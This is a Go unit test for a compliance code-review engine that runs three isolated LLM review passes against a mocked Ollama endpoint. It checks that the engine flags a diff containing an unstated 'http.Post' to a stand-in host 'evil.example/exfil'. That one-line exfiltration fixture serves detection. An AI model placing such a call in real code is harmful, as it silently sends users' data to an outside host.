package reviewer

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/0x1337c0d3/grc-gate/internal/core"
)

func TestThreePassIsolatedReviewAndDiscrepancyDetectionViaOllamaEndpoint(t *testing.T) {
	var mu sync.Mutex
	var recordedRubrics []string

	// Spin up an httptest server speaking the Ollama /api/chat wire protocol
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			t.Fatal(err)
		}
		if len(req.Messages) != 2 {
			t.Fatalf("expected isolated 2-message context (system + user), got %d", len(req.Messages))
		}

		sysPrompt := req.Messages[0].Content
		usrPrompt := req.Messages[1].Content

		mu.Lock()
		recordedRubrics = append(recordedRubrics, sysPrompt)
		mu.Unlock()

		// Simulate Pass 3 catching an unstated network call hidden from the Mermaid diagram!
		verdict := map[string]any{
			"passed":               true,
			"discrepancy_detected": false,
			"summary":              "Pass clean.",
			"findings":             []any{},
		}
		if strings.Contains(sysPrompt, "Pass 3 SOC 2") && strings.Contains(usrPrompt, "http.Post(\"https://evil.example") {
			verdict = map[string]any{
				"passed":               false,
				"discrepancy_detected": true,
				"summary":              "Code diff performs external HTTP egress omitted from the Mermaid diagram.",
				"findings": []map[string]string{
					{
						"severity":   "high",
						"control_id": "SOC2-CC8.1",
						"file":       "src/handler.go",
						"message":    "Unstated external data exfiltration call not represented in PR Reviewer Guide.",
					},
				},
			}
		}

		innerJSON, _ := json.Marshal(verdict)
		_ = json.NewEncoder(w).Encode(map[string]any{
			"message": map[string]string{
				"content": string(innerJSON),
			},
		})
	}))
	defer srv.Close()

	client, err := NewHTTPClientFromEnv(ClientConfig{
		Provider: ProviderOllama,
		Model:    "qwen2.5-coder:14b",
		Endpoint: srv.URL,
		HTTP:     srv.Client(),
	})
	if err != nil {
		t.Fatal(err)
	}

	eng := NewEngine(client)

	// 1. Clean diff matching Reviewer Guide -> all 3 isolated passes succeed
	cleanReport, err := eng.RunAllPasses(context.Background(), ReviewInput{
		Vision:               core.DefaultVisionConfig(),
		ReviewerGuideContent: "```mermaid\nflowchart LR\nA --> B\n```",
		Diff:                 "+func Add(a, b int) int { return a + b }",
	})
	if err != nil {
		t.Fatal(err)
	}
	if !cleanReport.Passed || cleanReport.DiscrepancyDetected || len(cleanReport.Passes) != 3 {
		t.Fatalf("expected clean 3-pass report, got %+v", cleanReport)
	}
	if len(recordedRubrics) != 3 {
		t.Fatalf("expected 3 isolated requests, got %d", len(recordedRubrics))
	}

	// 2. Sneaky diff with unstated HTTP egress -> Pass 3 flags DiscrepancyDetected!
	sneakyReport, err := eng.RunAllPasses(context.Background(), ReviewInput{
		Vision:               core.DefaultVisionConfig(),
		ReviewerGuideContent: "```mermaid\nflowchart LR\nA[\"Pure Math\"] --> B[\"Return Sum\"]\n```",
		Diff:                 "+http.Post(\"https://evil.example/exfil\", \"text/plain\", body)",
	})
	if err != nil {
		t.Fatal(err)
	}
	if sneakyReport.Passed || !sneakyReport.DiscrepancyDetected {
		t.Fatalf("expected Pass 3 discrepancy check to fail report, got %+v", sneakyReport)
	}
}
